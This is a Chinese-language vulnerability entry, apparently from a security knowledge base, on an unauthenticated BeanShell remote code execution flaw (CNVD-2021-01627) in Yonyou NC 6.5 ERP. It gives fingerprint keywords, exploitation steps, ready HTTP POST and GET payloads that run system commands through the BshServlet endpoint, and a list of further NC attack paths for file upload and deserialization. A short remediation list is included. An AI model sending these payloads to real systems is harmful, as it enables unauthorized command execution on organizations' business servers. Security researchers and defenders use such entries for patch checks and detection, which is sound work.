---
title: 用友 NC BshServlet 远程代码执行漏洞
severity: critical
product: yongyou
versions: NC 6.5
ports: 80, 8080
keywords: CNVD-2021-01627, rce, beanshell, 无需认证, 国产, erp, 用友, UFIDA, NC, yongyou, /servlet/, BshServlet
entry: 确认目标为用友 NC（页面标题/URL 特征 /nccloud/）
verified: false
sources: WgpSec AboutSecurity · Vuln/web/yongyou/CNVD-2021-01627.md
---

## 指纹

- 用友
- UFIDA
- NC
- yongyou
- /servlet/
- BshServlet

## 漏洞描述

用友 NC 6.5 版本中 `/servlet/~ic/bsh.servlet.BshServlet` 接口允许未授权访问 BeanShell 脚本执行引擎，攻击者可以直接执行任意 Java 代码。

## 影响版本

- 用友 NC 6.5

## 前置条件

- 无需认证
- 用友NC BeanShell接口可访问

## 利用步骤

1. 确认目标为用友 NC（页面标题/URL 特征 `/nccloud/`）
2. 访问 BeanShell Servlet
3. 执行任意命令

## Payload

```http
POST /servlet/~ic/bsh.servlet.BshServlet HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

bsh.script=exec("whoami")
```

```http
# 或直接 GET
GET /servlet/~ic/bsh.servlet.BshServlet?bsh.script=exec("id") HTTP/1.1
```

## 其他用友 NC 漏洞路径

```
/NCFindWeb?service=IPreAlertConfigService&filename=
/servlet/FileReceiveServlet          → 任意文件上传
/servlet/~ic/bsh.servlet.BshServlet  → BeanShell RCE
/ServiceDispatcherServlet            → 反序列化
```

## 验证方法

访问 BeanShell Servlet 页面，若返回 BeanShell 执行界面则确认漏洞存在。

## 修复建议

1. 升级至最新版本
2. 删除或限制 BeanShell Servlet 的访问
3. 配置 WAF 拦截相关路径

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/yongyou/CNVD-2021-01627.md`
